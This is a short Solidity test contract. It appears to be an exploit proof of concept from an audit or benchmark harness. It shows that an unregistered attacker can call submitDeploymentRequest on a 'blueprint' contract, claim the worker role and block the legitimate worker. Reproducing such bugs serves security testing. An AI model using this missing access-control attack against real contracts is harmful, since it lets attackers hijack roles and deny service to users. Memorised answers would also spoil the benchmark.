// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L03_r1 is ExhibitHarness {
    address internal attacker = address(0xA11CE1);
    address internal worker = address(0xB0B);
    address internal user = address(0xCAFE);

    function _makeRequest(bytes32 pid) internal returns (bytes32 reqId) {
        vm.prank(user);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "http://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(attacker);
        _victim(user);
        _protocol(address(blueprint));

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req1 = _makeRequest(pid1);
        bytes32 req2 = _makeRequest(pid2);

        bytes memory data1 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1);
        vm.prank(worker);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), data1);
        assertTrue(okBefore, "legit worker could not pick up before attack");

        // Unregistered attacker claims the worker role without any registration.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        bytes memory data2 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2);
        vm.prank(worker);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), data2);
        assertFalse(okAfter, "unregistered attacker did not block legit worker");
    }
}
